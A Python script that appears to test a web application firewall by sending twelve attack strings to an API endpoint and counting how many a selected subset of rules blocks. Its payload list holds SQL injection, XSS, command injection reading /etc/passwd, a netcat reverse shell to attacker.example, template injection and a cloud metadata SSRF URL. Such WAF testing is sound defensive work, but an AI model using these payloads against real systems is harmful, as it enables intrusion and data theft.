"""Sends 12 common attacks that the 15 selected rules are not built for.

The result shows the limits of the rule subset. A passed attack is not an engine error.
"""

import argparse
import urllib.error
import urllib.parse
import urllib.request

ATTACKS = [
    "' or '1'='1",
    "admin'--",
    "1; drop table users",
    "1' AND extractvalue(1,concat(0x7e,version()))--",
    "UNION/**/SELECT password/**/FROM users",
    "<svg/onload=alert(1)>",
    "javascript:alert(1)",
    "; cat /etc/passwd",
    "| nc attacker.example 4444 -e /bin/sh",
    "/etc/passwd",
    "{{7*7}}",
    "http://169.254.169.254/latest/meta-data/",
]


def send(base, attack):
    url = base.rstrip("/") + "/api/me?q=" + urllib.parse.quote(attack, safe="")
    try:
        with urllib.request.urlopen(url, timeout=10) as response:
            return response.status, response.headers
    except urllib.error.HTTPError as error:
        return error.code, error.headers


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    args = ap.parse_args()

    blocked = 0
    for attack in ATTACKS:
        status, headers = send(args.url, attack)
        if headers.get("X-Waf-Score") is None:
            raise SystemExit(f"No X-Waf-Score header for {attack!r}: status {status}")
        hit = status == 403
        blocked += hit
        print(f"  {'blocked' if hit else 'passed':8} {headers.get('X-Waf-Rules', ''):8} {attack}")
    print(f"Blocked: {blocked} of {len(ATTACKS)}")


if __name__ == "__main__":
    main()
